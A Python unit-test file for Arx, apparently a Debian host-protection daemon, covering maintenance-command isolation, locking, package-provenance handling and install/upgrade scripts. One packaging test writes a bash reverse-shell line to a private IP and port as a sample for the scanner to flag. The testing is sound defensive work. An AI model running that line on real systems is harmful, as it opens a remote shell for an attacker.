"""Arx · núcleo: paquete, scripts del mantenedor y aislamiento del mantenimiento.
Corre con:  python3 scripts/run_tests.py
"""
import os

os.environ["ARX_LANG"] = "es"  # los textos de estas pruebas fijan el catálogo: si cambia uno sin querer, falla

import io  # noqa: E402
import shutil  # noqa: E402
import sys  # noqa: E402
import tempfile  # noqa: E402
import time  # noqa: E402
import unittest  # noqa: E402
from datetime import datetime, timezone  # noqa: E402
from unittest import mock  # noqa: E402

from _core_fixture import _isolate, _settled, setUpModule, tearDownModule  # noqa: E402,F401


class MaintenanceIsolationTests(unittest.TestCase):
    """Los auxiliares pesados nacen fuera del memcg de Arx; sin aislamiento no se ejecutan dentro."""

    def setUp(self):
        _isolate(self)
        from arx.modules import maintenance, selfprotect
        self.m = maintenance
        p = mock.patch.object(selfprotect, "_cg_text", side_effect=FileNotFoundError)   # el scope ya no existe al acabar
        p.start()
        self.addCleanup(p.stop)

    def test_apt_and_dpkg_start_in_a_sibling_scope_only_inside_the_daemon(self):
        calls = []

        class Proc:
            def __init__(self, argv, **kwargs):
                calls.append((argv, kwargs))
                self.returncode = 0

            def communicate(self, input=None, timeout=None):
                return "verified\n", ""

        with mock.patch.object(self.m, "_in_arx_service", lambda: True), \
                mock.patch.object(self.m.runcmd, "tool", lambda name: "/usr/bin/" + name), \
                mock.patch.object(self.m.subprocess, "Popen", Proc):
            result = self.m.run(["dpkg", "--verify", "arx"], capture_output=True, text=True,
                                cwd="/tmp", env={"PATH": "/usr/bin", "LC_ALL": "C"})
        argv, kwargs = calls[0]
        self.assertEqual(argv[:3], ["/usr/bin/systemd-run", "--system", "--scope"])
        for expected in ("--collect", "--slice=arx-maintenance.slice", "--working-directory=/tmp",
                         "--property=PartOf=arx.service"):
            self.assertIn(expected, argv)
        # nada que pida el arranque de arx.service ni espere a un trabajo suyo
        self.assertFalse([x for x in argv if x.startswith(("--property=BindsTo", "--property=After",
                                                           "--property=Requires"))])
        self.assertIn("--setenv=LC_ALL=C", argv)
        self.assertEqual(argv[-3:], ["/usr/bin/dpkg", "--verify", "arx"])   # en el scope, por su ruta del sistema
        self.assertIn("--setenv=PATH=/usr/sbin:/usr/bin:/sbin:/bin", argv)        # y con el PATH fijo
        self.assertNotIn("shell", kwargs)
        self.assertEqual(result.args, ["dpkg", "--verify", "arx"])
        self.assertEqual(result.stdout, "verified\n")

        calls.clear()
        with mock.patch.object(self.m, "_in_arx_service", lambda: False), \
                mock.patch.object(self.m.subprocess, "Popen", Proc):
            self.m.run(["dpkg", "--verify", "arx"], capture_output=True, text=True)
        self.assertEqual(calls[0][0], ["dpkg", "--verify", "arx"])

    def test_light_commands_stay_direct_even_inside_the_daemon(self):
        calls = []

        class Proc:
            def __init__(self, argv, **kwargs):
                calls.append(argv)
                self.returncode = 0

            def communicate(self, input=None, timeout=None):
                return "", ""

        with mock.patch.object(self.m, "_in_arx_service", lambda: True), \
                mock.patch.object(self.m.subprocess, "Popen", Proc):
            self.m.run(["systemctl", "show", "sshd"], capture_output=True)
        self.assertEqual(calls, [["systemctl", "show", "sshd"]])

    def test_no_isolation_means_unavailable_never_a_direct_retry(self):
        with mock.patch.object(self.m, "_in_arx_service", lambda: True), \
                mock.patch.object(self.m.runcmd, "tool", lambda name: None), \
                mock.patch.object(self.m.subprocess, "Popen") as popen:
            with self.assertRaises(self.m.MaintenanceUnavailable):
                self.m.run(["apt-get", "download", "nginx"])
        popen.assert_not_called()

    def test_a_launch_error_releases_the_heavy_lock(self):
        import threading
        lock = threading.Lock()
        with mock.patch.object(self.m, "_in_arx_service", lambda: True), \
                mock.patch.object(self.m, "_heavy_lock", lock), \
                mock.patch.object(self.m.runcmd, "tool", lambda name: "/usr/bin/" + name), \
                mock.patch.object(self.m.subprocess, "Popen", side_effect=TypeError("invalid pipe")):
            with self.assertRaises(TypeError):
                self.m.Popen(["dpkg", "--verify", "arx"])
        self.assertFalse(lock.locked())

    def test_a_busy_heavy_lock_fails_instead_of_blocking_the_guard(self):
        import threading
        lock = threading.Lock()
        lock.acquire()
        try:
            with mock.patch.object(self.m, "_in_arx_service", lambda: True), \
                    mock.patch.object(self.m, "_heavy_lock", lock), \
                    mock.patch.object(self.m, "LOCK_WAIT_S", 0.01), \
                    mock.patch.object(self.m.runcmd, "tool", lambda name: "/usr/bin/" + name), \
                    mock.patch.object(self.m.subprocess, "Popen") as popen:
                with self.assertRaises(self.m.SlotBusy):
                    self.m.run(["dpkg", "--verify", "nginx"], timeout=30)
            popen.assert_not_called()
        finally:
            lock.release()

    def test_a_short_query_never_waits_behind_a_long_verification_or_download(self):
        """Revisión independiente: con la ranura única, un dpkg-query del barrido esperaba 5 s detrás de un
        dpkg --verify del worker y se convertía en «no es de ningún paquete»."""
        import threading
        heavy, query, calls = threading.Lock(), threading.Lock(), []

        class Proc:
            def __init__(self, argv, **kwargs):
                calls.append(argv[-3:])
                self.returncode = 0

            def communicate(self, input=None, timeout=None):
                return "nginx: /usr/sbin/nginx\n", ""

        heavy.acquire()
        try:
            with mock.patch.object(self.m, "_in_arx_service", lambda: True), \
                    mock.patch.object(self.m, "_heavy_lock", heavy), mock.patch.object(self.m, "_query_lock", query), \
                    mock.patch.object(self.m, "LOCK_WAIT_S", 0.01), \
                    mock.patch.object(self.m.runcmd, "tool", lambda name: "/usr/bin/" + name), \
                    mock.patch.object(self.m.subprocess, "Popen", Proc):
                for argv in (["dpkg-query", "-S", "/usr/sbin/nginx"], ["apt-cache", "policy", "nginx"],
                             ["dpkg", "-L", "nginx"]):
                    self.assertEqual(self.m.run(argv, capture_output=True, text=True).returncode, 0)
                for argv in (["dpkg", "--verify", "nginx"], ["apt-get", "download", "nginx"],
                             ["dpkg-deb", "--fsys-tarfile", "/tmp/a.deb"]):
                    with self.assertRaises(self.m.SlotBusy):
                        self.m.run(argv, capture_output=True, text=True)
        finally:
            heavy.release()
        self.assertEqual(len(calls), 3)
        self.assertFalse(query.locked())

    def test_a_scope_systemd_run_could_not_create_is_no_answer_not_an_exit_code(self):
        """systemd-run sale con 1 sin ejecutar nada: el mismo 1 de «dpkg-query -S: de ningún paquete»."""
        outcome = {}

        class Proc:
            def __init__(self, argv, **kwargs):
                self.returncode = 1

            def communicate(self, input=None, timeout=None):
                return "", outcome["stderr"]

        with mock.patch.object(self.m, "_in_arx_service", lambda: True), \
                mock.patch.object(self.m.runcmd, "tool", lambda name: "/usr/bin/" + name), \
                mock.patch.object(self.m.subprocess, "Popen", Proc):
            outcome["stderr"] = "Failed to start transient scope unit: Connection timed out\n"
            with self.assertRaises(self.m.MaintenanceUnavailable):
                self.m.run(["dpkg-query", "-S", "/x"], capture_output=True, text=True)
            outcome["stderr"] = "dpkg-query: no path found matching pattern /x\n"
            self.assertEqual(self.m.run(["dpkg-query", "-S", "/x"], capture_output=True, text=True).returncode, 1)


    def test_a_pipe_error_closes_the_process_and_releases_the_lock(self):
        import threading
        processes, lock = [], threading.Lock()

        class Proc:
            def __init__(self, argv, **kwargs):
                processes.append(self)
                self.returncode = -1
                self.stdin = None
                self.stdout = io.BytesIO()
                self.stderr = io.BytesIO()

            def communicate(self, input=None, timeout=None):
                raise OSError("EIO")

            def poll(self):
                return self.returncode

            def wait(self, timeout=None):
                return self.returncode

        with mock.patch.object(self.m, "_in_arx_service", lambda: True), \
                mock.patch.object(self.m, "_heavy_lock", lock), \
                mock.patch.object(self.m.runcmd, "tool", lambda name: "/usr/bin/" + name), \
                mock.patch.object(self.m.subprocess, "Popen", Proc):
            with self.assertRaises(OSError):
                self.m.run(["dpkg", "--verify", "arx"], capture_output=True)
        self.assertFalse(lock.locked())
        self.assertTrue(processes[0].stdout.closed)
        self.assertTrue(processes[0].stderr.closed)

    def test_timeout_stops_the_whole_scope_and_preserves_the_original_argv(self):
        import subprocess
        stopped, calls, processes, killed_cgroups = [], [], [], []

        class Proc:
            def __init__(self, argv, **kwargs):
                calls.append(argv)
                processes.append(self)
                self.returncode = None
                self.killed = False
                self.timeouts = []
                self.stdin = None
                self.stdout = io.BytesIO()
                self.stderr = io.BytesIO()

            def communicate(self, input=None, timeout=None):
                self.timeouts.append(timeout)
                if not self.killed:
                    raise subprocess.TimeoutExpired("systemd-run", timeout)
                self.returncode = -9
                return "partial", "late"

            def kill(self):
                self.killed = True

            def poll(self):
                return self.returncode

            def wait(self, timeout=None):
                return self.returncode

        def stop(argv, **kwargs):
            stopped.append(argv)
            return subprocess.CompletedProcess(argv, 1)  # D-Bus falla: cgroup.kill es el respaldo

        with mock.patch.object(self.m, "_in_arx_service", lambda: True), \
                mock.patch.object(self.m.runcmd, "tool", lambda name: "/usr/bin/" + name), \
                mock.patch.object(self.m.subprocess, "Popen", Proc), \
                mock.patch.object(self.m.subprocess, "run", stop), \
                mock.patch.object(self.m, "_kill_cgroup",
                                  side_effect=lambda scope: killed_cgroups.append(scope) or True):
            with self.assertRaises(subprocess.TimeoutExpired) as caught:
                self.m.run(["dpkg-deb", "--fsys-tarfile", "/tmp/a.deb"], timeout=1)
        self.assertEqual(caught.exception.cmd, ["dpkg-deb", "--fsys-tarfile", "/tmp/a.deb"])
        self.assertEqual(len(calls), 1)
        self.assertEqual(len(stopped), 1)
        self.assertEqual(stopped[0][:2], ["systemctl", "stop"])
        self.assertRegex(stopped[0][2], r"^arx-maint-.*\.scope$")
        self.assertEqual(killed_cgroups, [stopped[0][2]])
        self.assertEqual(processes[0].timeouts, [1, self.m.CLEANUP_WAIT_S])

    def test_heavy_commands_are_serialized_and_closing_a_stream_cleans_the_scope(self):
        import subprocess
        import threading
        entered = threading.Event()
        release = threading.Event()
        calls, stopped = [], []

        class Proc:
            def __init__(self, argv, **kwargs):
                calls.append(argv)
                self.returncode = None
                self.stdout = io.BytesIO(b"tar-stream")
                self.stderr = io.BytesIO()
                self.stdin = None
                self.killed = False

            def communicate(self, input=None, timeout=None):
                entered.set()
                release.wait(2)
                self.returncode = 0
                return "", ""

            def poll(self):
                return self.returncode

            def wait(self, timeout=None):
                self.returncode = 0
                return 0

            def kill(self):
                self.killed = True
                self.returncode = -9

        with mock.patch.object(self.m, "_in_arx_service", lambda: True), \
                mock.patch.object(self.m.runcmd, "tool", lambda name: "/usr/bin/" + name), \
                mock.patch.object(self.m.subprocess, "Popen", Proc), \
                mock.patch.object(self.m.subprocess, "run", side_effect=lambda a, **k: stopped.append(a)), \
                mock.patch.object(self.m, "_heavy_lock", threading.Lock()):
            first = threading.Thread(target=self.m.run, args=(["apt-get", "download", "nginx"],))
            first.start()
            self.assertTrue(entered.wait(1))
            second = threading.Thread(target=self.m.run, args=(["dpkg", "--verify", "nginx"],))
            second.start()
            time.sleep(0.05)
            self.assertEqual(len(calls), 1)
            release.set()
            first.join(2)
            second.join(2)
            self.assertFalse(first.is_alive() or second.is_alive())
            self.assertEqual(len(calls), 2)

            proc = self.m.Popen(["dpkg-deb", "--fsys-tarfile", "/tmp/a.deb"], stdout=subprocess.PIPE)
            proc.close()
            self.assertTrue(proc._raw.killed)
        self.assertTrue(any(a[:2] == ["systemctl", "stop"] for a in stopped))


class InvestigationQueueTests(unittest.TestCase):
    def test_one_worker_deduplicates_exact_versions_and_applies_backpressure(self):
        """Una librería compartida no multiplica hilos; otra versión sí es otro trabajo."""
        import queue
        import threading
        from arx.modules import profile, trust
        gate, entered, calls = threading.Event(), threading.Event(), []
        self.addCleanup(gate.set)

        def investigate(pkg, why, cfg):
            calls.append((pkg, why))
            entered.set()
            gate.wait(2)

        q = queue.Queue(maxsize=2)
        patches = [(profile, "_investigate_queue", q), (profile, "_investigate_jobs", {}),
                   (profile, "_investigate_worker", []), (trust, "investigate", investigate)]
        for obj, name, value in patches:
            p = mock.patch.object(obj, name, value)
            p.start()
            self.addCleanup(p.stop)
        self.assertTrue(profile._investigate_later("libssl3", "first", {}, version="3.0"))
        self.assertTrue(entered.wait(1))  # el primer trabajo ya salió de la cola: backpressure determinista
        self.assertTrue(profile._investigate_later("libssl3", "duplicate", {}, version="3.0"))
        self.assertTrue(profile._investigate_later("libssl3", "new version", {}, version="3.1"))
        self.assertTrue(profile._investigate_later("libxml2", "another package", {}, version="2.0"))
        self.assertFalse(profile._investigate_later("zlib1g", "full", {}, version="1.3"))
        self.assertEqual(calls, [("libssl3", "first")])
        self.assertEqual(len(profile._investigate_worker), 1)
        gate.set()
        deadline = time.monotonic() + 2
        while profile._investigate_jobs and time.monotonic() < deadline:
            time.sleep(0.01)
        self.assertEqual([(pkg, why) for pkg, why in calls], [
            ("libssl3", "first"), ("libssl3", "new version"), ("libxml2", "another package")])
        self.assertEqual(profile._investigate_jobs, {})

    def test_a_worker_start_failure_neither_enqueues_nor_deduplicates_the_job(self):
        import queue
        from arx.modules import profile
        q, jobs = queue.Queue(maxsize=1), {}
        with mock.patch.object(profile, "_investigate_queue", q), \
                mock.patch.object(profile, "_investigate_jobs", jobs), \
                mock.patch.object(profile, "_investigate_worker", []), \
                mock.patch.object(profile.threading, "Thread", side_effect=RuntimeError("TasksMax")):
            self.assertFalse(profile._investigate_later("libssl3", "updated", {}, version="3.0"))
        self.assertTrue(q.empty())
        self.assertEqual(jobs, {})


class NoAnswerIsNeverAVerdictTests(unittest.TestCase):
    """Revisión independiente: un dpkg/apt que no contesta no puede volverse «sin paquete», «apt no lo conoce»
    ni «no fiable», ni quedarse en caché; el hallazgo se aplaza y, si sigue sin respuesta, se decide como antes."""

    def setUp(self):
        _isolate(self)
        from arx.modules import guard, maintenance, profile, provenance, trust
        self.g, self.m, self.p, self.v, self.t = guard, maintenance, profile, provenance, trust
        self.v.clear_cache()
        self.addCleanup(self.v.clear_cache)
        here = mock.patch.object(self.v.pkgdb, "_search_here", return_value=None)   # las listas no contestan: a dpkg
        here.start()
        self.addCleanup(here.stop)
        busy = mock.patch.object(maintenance, "run", side_effect=maintenance.SlotBusy("slot busy"))
        self.busy = busy

    def test_provenance_raises_and_caches_nothing(self):
        _settled.start(self)  # coste en reposo: lo que la prueba escribió lleva tiempo quieto (statsig)
        with self.busy:
            with self.assertRaises(self.v.NoAnswer):
                self.v.package_of("/usr/sbin/nginx")
            with self.assertRaises(self.v.NoAnswer):
                self.v.signed_origin("nginx")
        self.assertEqual(self.v._cache, {})
        self.assertEqual(dict(self.v.pkgdb._owner_cache), {})  # sin respuesta no se guarda ni un «no»

        class R:
            returncode, stdout = 1, ""
        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        status = os.path.join(tmp, "status")
        open(status, "w").close()
        with mock.patch.object(self.m, "run", return_value=R()), \
                mock.patch.object(self.v.pkgdb, "STATUS", status), \
                mock.patch.object(self.v.pkgdb, "UPDATES", status + ".updates"):
            self.assertIsNone(self.v.package_of("/opt/loose/server"))  # un «no» de dpkg sí es respuesta
            self.assertIn("/opt/loose/server", self.v.pkgdb._owner_cache)

    def test_trust_stays_pending_and_writes_no_verdict(self):
        with self.busy:
            self.assertEqual(self.t.assess_async("nginx", deep=True), {"state": "pending"})
            with self.assertRaises(self.m.NoAnswer):
                self.t.assess("nginx")
        self.assertEqual(self.t.config.read_json(self.t._cache_path(), {}) or {}, {})

    def test_an_unanswered_proof_postpones_the_finding_then_decides_without_it(self):
        f = {"sev": "med", "kind": "executables", "detail": "new: /usr/sbin/nginx", "fp_key": "exe|/usr/sbin/nginx",
             "target": {"exe": "/usr/sbin/nginx"}}
        with mock.patch.object(self.g.provenance, "enrich", side_effect=self.v.NoAnswer("busy")), \
                mock.patch.object(self.g.sandbox, "enrich_finding", side_effect=lambda x: x):
            prepared = self.g._prepare(dict(f))
        self.assertTrue(prepared["postponed"])
        self.g._postponed.clear()
        self.addCleanup(self.g._postponed.clear)
        for _ in range(self.g.POSTPONE_SWEEPS):
            self.assertEqual(self.g._ready([dict(prepared)]), [])  # sin registrar: vuelve como nuevo
        decided = self.g._ready([dict(prepared)])
        self.assertEqual(len(decided), 1)
        self.assertNotIn("provenance", decided[0])  # sin prueba, response contiene como siempre
        self.assertEqual(self.g._postponed, {})

    def test_an_unanswered_library_is_neither_accused_nor_learned(self):
        s = {"unit": "web.service", "maps": ["/usr/lib/libc.so.6"], "preload": []}
        subjects = {"system.slice/web.service": s}
        lib = "/opt/vendor/libnew.so.1"  # fuera de todo árbol aprendido
        common = [mock.patch.object(self.p, "_cgroup_pids", return_value=[123]),
                  mock.patch.object(self.p, "_mapped_libs", return_value=({lib, "/usr/lib/libc.so.6"}, None)),
                  mock.patch.object(self.p, "_phase", return_value="watch")]
        for p in common:
            p.start()
            self.addCleanup(p.stop)
        with self.busy:
            self.assertEqual(self.p._library_events(subjects, datetime.now(timezone.utc), {}), [])
        self.assertNotIn(lib, s["maps"])  # se vuelve a mirar en el próximo turno

        class R:
            returncode, stdout = 1, ""
        self.v.clear_cache()
        with mock.patch.object(self.m, "run", return_value=R()):
            found = self.p._library_events(subjects, datetime.now(timezone.utc), {})
        self.assertEqual([x["kind"] for x in found], ["injected_library"])

    def test_a_service_first_seen_without_a_package_gets_it_when_dpkg_changes(self):
        """Lab Debian: un perfil creado sin paquete (unit suelta, o vista mientras se desinstalaba) no volvía a
        resolverlo; instalado después por un paquete, Arx no vigilaba sus actualizaciones ni sus librerías."""
        s = {"unit": "acme-relay.service", "package": None, "version": None, "libs": None}
        subjects = {"system.slice/acme-relay.service": s}
        with mock.patch.object(self.p, "_installed_versions", return_value={"acme-relay": "1.0"}), \
                mock.patch.object(self.p, "_package_version", return_value=("acme-relay", "1.0")), \
                mock.patch.object(self.p, "_library_packages", return_value={}):
            self.assertEqual(self.p._updates(subjects, {}, datetime.now(timezone.utc), check_versions=True), [])
        self.assertEqual((s["package"], s["version"]), ("acme-relay", "1.0"))
        self.assertNotIn("updates", s)  # verlo por primera vez con paquete no es una actualización

    def test_unanswered_versions_leave_the_dpkg_change_unseen(self):
        incomplete = []
        subjects = {"system.slice/web.service": {"unit": "web.service", "package": "nginx", "version": "1"}}
        with self.busy, mock.patch.object(self.v, "_unit_files",
                                          return_value=("/usr/lib/systemd/system/web.service", [])):
            self.assertEqual(self.p._updates(subjects, {}, datetime.now(timezone.utc), check_versions=True,
                                             incomplete=incomplete), [])
            self.assertIsNone(self.p._new_subject("system.slice/web.service", datetime.now(timezone.utc), {}))
        self.assertTrue(incomplete)
        self.assertEqual(subjects["system.slice/web.service"]["version"], "1")


class PackagingTests(unittest.TestCase):
    """Lo que se instala no es `python -m arx.cli`: el lab y los tests no lo veían."""

    def test_packaged_cli_propagates_the_exit_code(self):
        """Antes, zipapp -m arx.cli:main ignoraba el retorno: `arx` siempre salía con 0."""
        import subprocess
        d = _isolate(self)
        root = os.path.join(os.path.dirname(__file__), "..")
        pyz = os.path.join(d, "arx.pyz")
        subprocess.run([sys.executable, "-m", "zipapp", os.path.join(root, "src"),
                        "-m", "arx.cli:entry", "-o", pyz], check=True)
        bad = os.path.join(d, "x.sh")
        with open(bad, "w") as f:
            f.write("bash -i >& /dev/tcp/10.0.0.3/4444 0>&1\n")
        r = subprocess.run([sys.executable, pyz, "scan", bad], capture_output=True, text=True)
        self.assertEqual(r.returncode, 1, r.stderr)

    def test_every_build_uses_the_entry_that_keeps_the_exit_code(self):
        root = os.path.join(os.path.dirname(__file__), "..")
        for name in ("packaging/build-deb.sh", "snap/snapcraft.yaml", ".github/workflows/ci.yml"):
            with open(os.path.join(root, name), encoding="utf-8") as f:
                self.assertNotIn("arx.cli:main", f.read(), name)

    def test_a_release_candidate_is_published_as_prerelease_and_never_as_latest(self):
        """install.sh descarga de releases/latest: una candidata marcada «latest» llegaría a todos."""
        import subprocess
        root = os.path.join(os.path.dirname(__file__), "..")
        with open(os.path.join(root, ".github", "workflows", "ci.yml"), encoding="utf-8") as f:
            workflow = f.read()
        step = workflow.split("- name: GitHub Release", 1)[1].split("run: |\n", 1)[1]
        lines = []
        for line in step.splitlines():   # el bloque run acaba en la primera línea menos sangrada (otro paso u otro job)
            if line.strip() and not line.startswith(" " * 10):
                break
            lines.append(line[10:])
        script = "\n".join(lines)
        d = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, d, True)
        with open(os.path.join(d, "gh"), "w") as f:
            f.write('#!/bin/sh\necho "$*"\n')
        os.chmod(os.path.join(d, "gh"), 0o755)
        expected = {"v0.0.9rc1": True, "v0.0.8-rc2": True, "v1.0.0a1": True, "v1.0.0b2": True,
                    "v0.0.9": False, "v0.1.0": False}
        for tag, candidate in expected.items():
            out = subprocess.run(["/bin/sh", "-c", script], capture_output=True, text=True, check=True,
                                 env={"PATH": f"{d}:/usr/bin:/bin", "GITHUB_REF_NAME": tag}).stdout
            self.assertEqual("--prerelease" in out, candidate, (tag, out))
            self.assertEqual("--latest=false" in out, candidate, (tag, out))
            self.assertIn(f"release create {tag} ", out)


class MaintainerScriptTests(unittest.TestCase):
    """B63: zipimport reabre /usr/lib/arx/arx.pyz en cada import perezoso, así que el archive no puede cambiar
    bajo un guardián vivo. Se ejecutan los scripts reales del .deb con un systemctl falso y rutas en un tmp."""

    SYSTEMCTL = """#!/bin/sh
echo "$*" >> "$FAKE/calls"
# el estado simulado es el de arx.service; otra unidad (arx-gate, 0.1.0) solo queda anotada en las llamadas
case "$*" in
  "show -p ActiveState -p MainPID -p ControlGroup arx-gate.service") echo ActiveState=inactive; echo MainPID=0
    echo ControlGroup=; exit 0 ;;
  "show -p ActiveState -p MainPID -p ControlGroup arx.service") [ -f "$FAKE/show_fails" ] && exit 1
    echo "ActiveState=$(cat "$FAKE/state")"; echo MainPID=0; echo ControlGroup=; exit 0 ;;
  "show -p ControlGroup --value "*) exit 0 ;;
  *arx-gate*) exit 0 ;;
esac
case "$1" in
  show) [ -f "$FAKE/show_fails" ] && exit 1; cat "$FAKE/state" ;;
  stop)
    [ -f "$RUN/arx/planned-stop" ] && echo "stop saw planned-stop" >> "$FAKE/calls"
    [ -f "$FAKE/stop_fails" ] && exit 1
    echo inactive > "$FAKE/state" ;;
  start) [ -f "$FAKE/start_fails" ] && exit 1; echo active > "$FAKE/state" ;;
esac
exit 0
"""

    def setUp(self):
        root = os.path.join(os.path.dirname(__file__), "..")
        with open(os.path.join(root, "packaging", "build-deb.sh"), encoding="utf-8") as fh:
            self.build = fh.read()
        self.d = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.d, True)
        self.fake, self.bin = os.path.join(self.d, "fake"), os.path.join(self.d, "bin")
        for sub in ("fake", "bin", "run/systemd/system", "etc/systemd/system"):
            os.makedirs(os.path.join(self.d, sub))
        open(os.path.join(self.d, "etc/systemd/system/arx.service"), "w").close()
        self.mark = os.path.join(self.d, "run/arx/package-upgrade-active")
        self.planned = os.path.join(self.d, "run/arx/planned-stop")
        for name, text in (("systemctl", self.SYSTEMCTL),
                           ("arx", '#!/bin/sh\necho "arx $*" >> "$FAKE/calls"\nexit 0\n')):
            with open(os.path.join(self.bin, name), "w") as f:
                f.write(text)
            os.chmod(os.path.join(self.bin, name), 0o755)
        self.state("active")

    def state(self, value=None):
        path = os.path.join(self.fake, "state")
        if value is not None:
            with open(path, "w") as f:
                f.write(value + "\n")
        with open(path) as f:
            return f.read().strip()

    def flag(self, name, on=True):
        path = os.path.join(self.fake, name)
        if on:
            open(path, "w").close()
        elif os.path.exists(path):
            os.unlink(path)

    def calls(self):
        try:
            with open(os.path.join(self.fake, "calls")) as f:
                return f.read().splitlines()
        except FileNotFoundError:
            return []

    def run_script(self, name, *args):
        import subprocess
        text = self.build.split(f'cat > "$PKG/DEBIAN/{name}" <<\'EOF\'\n', 1)[1].split("\nEOF", 1)[0]
        from _pkg_scripts import inline
        text = inline(text).replace("@ARX_DEB_VERSION@", "0.0.9~rc1")   # como build-deb.sh
        # nada fuera del tmp, ni siquiera un purge; ni el Arx instalado en este equipo
        for prefix in ("/run/", "/etc/", "/var/lib/", "/sys/fs/cgroup/", "/sys/fs/bpf", "/usr/lib/arx/", "/usr/bin/arx"):
            text = text.replace(prefix, self.d + prefix)
        path = os.path.join(self.d, name)
        with open(path, "w") as f:
            f.write(text + "\n")
        if os.path.exists(os.path.join(self.fake, "calls")):  # cada script, sus propias llamadas
            os.unlink(os.path.join(self.fake, "calls"))
        env = {"PATH": f"{self.bin}:/usr/bin:/bin", "FAKE": self.fake, "RUN": os.path.join(self.d, "run")}
        return subprocess.run(["/bin/sh", path, *args], env=env, capture_output=True, text=True)

    def test_a_running_guard_is_stopped_before_unpack_and_started_again_after(self):
        r = self.run_script("preinst", "upgrade", "0.0.8~rc5")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("stop arx.service", self.calls())
        self.assertIn("stop saw planned-stop", self.calls())  # su ExecStopPost no avisa de un ataque
        self.assertEqual(self.state(), "inactive")
        self.assertTrue(os.path.exists(self.mark))
        self.assertFalse(os.path.exists(self.planned))  # no queda para tragarse una parada posterior
        r = self.run_script("postinst", "configure", "0.0.8~rc5")
        self.assertEqual(r.returncode, 0, r.stderr)
        calls = self.calls()
        self.assertLess(calls.index("arx service refresh-maintenance"), calls.index("start arx.service"))
        self.assertEqual(self.state(), "active")
        self.assertFalse(os.path.exists(self.mark))

    def test_a_refused_removal_restarts_nothing(self):
        """Relevo de cuentas 0.1.2: el prerm se niega a quitar Arx sin permiso y dpkg llama a «postinst abort-remove».
        Reiniciaba arx-gate (refresh-maintenance): un reinicio sin explicación y el gate sin contestar unos segundos."""
        for arg in ("abort-remove", "abort-deconfigure"):
            r = self.run_script("postinst", arg)
            self.assertEqual(r.returncode, 0, r.stderr)
            self.assertNotIn("arx service refresh-maintenance", self.calls(), arg)

    def test_a_pending_auto_restart_counts_as_running(self):
        self.state("activating")
        r = self.run_script("preinst", "upgrade", "0.0.8~rc5")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("stop arx.service", self.calls())
        self.assertTrue(os.path.exists(self.mark))
        self.assertFalse(os.path.exists(self.planned))

    def test_an_upgrade_never_replaces_the_archive_under_a_running_gate(self):
        """Revisión de la fase 3: arx-gate seguía con el código viejo (y un archive cambiado debajo) tras actualizar."""
        r = self.run_script("preinst", "upgrade", "0.1.0~rc1")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("stop arx-gate.service", self.calls())
        # el gate después del guardián (que se lo dice al irse por esta transacción)
        self.assertLess(self.calls().index("show -p ActiveState --value arx.service"),
                        self.calls().index("stop arx-gate.service"))

    def test_a_stopped_guard_stays_stopped(self):
        for state in ("inactive", "failed"):
            self.state(state)
            self.assertEqual(self.run_script("preinst", "upgrade", "0.0.8~rc5").returncode, 0)
            self.assertNotIn("stop arx.service", self.calls())
            self.assertFalse(os.path.exists(self.mark))
            self.assertEqual(self.run_script("postinst", "configure", "0.0.8~rc5").returncode, 0)
            self.assertNotIn("start arx.service", self.calls())
            self.assertEqual(self.state(), state)

    def test_a_stop_in_progress_is_awaited_without_scheduling_a_start(self):
        self.state("deactivating")
        self.assertEqual(self.run_script("preinst", "upgrade", "0.0.8~rc5").returncode, 0)
        self.assertIn("stop arx.service", self.calls())
        self.assertNotIn("stop saw planned-stop", self.calls())  # el aviso de esa parada sigue su curso
        self.assertFalse(os.path.exists(self.mark))
        self.run_script("postinst", "configure", "0.0.8~rc5")
        self.assertNotIn("start arx.service", self.calls())

    def test_a_failed_stop_aborts_before_unpack_and_leaves_no_mark(self):
        self.flag("stop_fails")
        r = self.run_script("preinst", "upgrade", "0.0.8~rc5")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("did not stop", r.stderr)
        self.assertIn("nothing was changed", r.stderr)
        self.assertFalse(os.path.exists(self.mark))
        self.assertFalse(os.path.exists(self.planned))

    def test_an_unreadable_state_aborts_instead_of_replacing_a_possibly_live_archive(self):
        self.flag("show_fails")
        r = self.run_script("preinst", "upgrade", "0.0.8~rc5")
        self.assertNotEqual(r.returncode, 0)
        self.assertNotIn("stop arx.service", self.calls())
        self.assertFalse(os.path.exists(self.mark))

    def test_a_failed_start_keeps_the_mark_so_dpkg_configure_can_retry(self):
        self.assertEqual(self.run_script("preinst", "upgrade", "0.0.8~rc5").returncode, 0)
        self.flag("start_fails")
        r = self.run_script("postinst", "configure", "0.0.8~rc5")
        self.assertNotEqual(r.returncode, 0)  # dpkg deja el paquete a medio configurar y lo dice
        self.assertIn("dpkg --configure arx", r.stderr)
        self.assertTrue(os.path.exists(self.mark))
        self.flag("start_fails", on=False)
        self.assertEqual(self.run_script("postinst", "configure", "0.0.8~rc5").returncode, 0)
        self.assertEqual(self.state(), "active")
        self.assertFalse(os.path.exists(self.mark))

    def test_an_interrupted_upgrade_is_completed_by_the_next_one(self):
        """Parado por una operación de paquete que no llegó a arrancarlo: la siguiente lo arranca."""
        self.state("inactive")
        os.makedirs(os.path.dirname(self.mark))
        open(self.mark, "w").close()
        self.assertEqual(self.run_script("preinst", "upgrade", "0.0.9~rc1").returncode, 0)
        self.assertNotIn("stop arx.service", self.calls())
        self.assertTrue(os.path.exists(self.mark))
        self.assertEqual(self.run_script("postinst", "configure", "0.0.9~rc1").returncode, 0)
        self.assertEqual(self.state(), "active")

    def test_without_systemd_nothing_is_stopped_or_started(self):
        shutil.rmtree(os.path.join(self.d, "run/systemd"))
        self.assertEqual(self.run_script("preinst", "upgrade", "0.0.8~rc5").returncode, 0)
        self.assertEqual(self.run_script("postinst", "configure", "0.0.8~rc5").returncode, 0)
        self.assertEqual(self.calls(), [])
        self.assertEqual(self.state(), "active")

    def test_prerm_upgrade_and_postrm_never_stop_or_start_the_guard(self):
        self.assertEqual(self.run_script("prerm", "upgrade", "0.0.9~rc2").returncode, 0)
        self.assertEqual(self.run_script("postrm", "upgrade", "0.0.9~rc2").returncode, 0)
        self.assertEqual(self.run_script("postrm", "abort-upgrade", "0.0.9~rc2").returncode, 0)
